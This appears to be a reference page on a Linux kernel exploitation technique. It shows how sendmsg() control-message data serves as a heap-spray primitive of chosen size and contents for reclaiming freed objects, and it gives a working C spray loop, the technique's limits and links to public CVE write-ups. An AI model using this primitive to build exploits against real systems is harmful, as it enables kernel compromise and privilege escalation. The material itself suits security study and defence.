# sendmsg ancillary data spray

> Use the control-message (ancillary data) path of `sendmsg()` to make a kmalloc allocation of attacker-chosen size and contents, as a kernel heap-spray / UAF-reclaim primitive.

## Mechanism

`sendmsg()` carries optional out-of-band control data (`struct cmsghdr` / SCM ancillary data) described by `msg_control` and `msg_controllen`. The kernel copies that control buffer into a freshly allocated kernel buffer whose size equals the user-supplied `msg_controllen`.

!!! note
    In `___sys_sendmsg()`, when `ctl_len` exceeds the small on-stack buffer, the kernel does `ctl_buf = sock_kmalloc(sk, ctl_len, GFP_KERNEL)` — i.e. `kmalloc(ctl_len, ...)` of an **attacker-chosen size**, landing in the matching `kmalloc-N` cache — then `copy_from_user(ctl_buf, msg_control, ctl_len)` fills it with **attacker-chosen bytes**. This is an ideal slab-spray / reclaim primitive: pick `msg_controllen` to target a cache, fill the buffer to overlay a freed victim object.

The allocation lives for the duration of `sock_sendmsg()`; with a blocking socket the attacker can keep it resident as long as needed to win a UAF race.

## Walkthrough

Spray `kmalloc-N` with controlled bytes via a control message:

```c
char ctl[256];                       // becomes the kernel allocation
struct cmsghdr *c = (void*)ctl;
c->cmsg_len   = sizeof(ctl);         // total control length -> kmalloc size
c->cmsg_level = SOL_TCP;             // anything != SOL_SOCKET so __scm_send skips it
c->cmsg_type  = 0;
memset(ctl + sizeof(*c), 0x41, sizeof(ctl) - sizeof(*c));   // controlled payload

struct msghdr m = { .msg_control = ctl, .msg_controllen = sizeof(ctl) };
struct iovec iov = { .iov_base = "x", .iov_len = 1 };
m.msg_iov = &iov; m.msg_iovlen = 1;
for (int i = 0; i < 256; i++) sendmsg(fd, &m, 0);   // spray
```

Expected result: each call allocates a `sizeof(ctl)`-byte kernel buffer filled with `0x41`, reclaiming freed slots of that size.

!!! warning
    The leading 16 bytes are consumed by the `cmsghdr` header, so this spray cannot control the **first 16 bytes** of the target object — useless for objects whose leading pointer must be sprayed. It is also bounded by `sysctl_optmem_max` (`/proc/sys/net/core/optmem_max`). Use a `cmsg_level` other than `SOL_SOCKET` so `__scm_send()` does not consume/parse the data.

## References

- [CVE-2017-11176: A step-by-step Linux Kernel exploitation, part 3/4 (Lexfo)](https://blog.lexfo.fr/cve-2017-11176-linux-kernel-exploitation-part3.html)
- [Linux Kernel universal heap spray (Vitaly Nikolenko, duasynt)](https://duasynt.com/blog/linux-kernel-heap-spray)
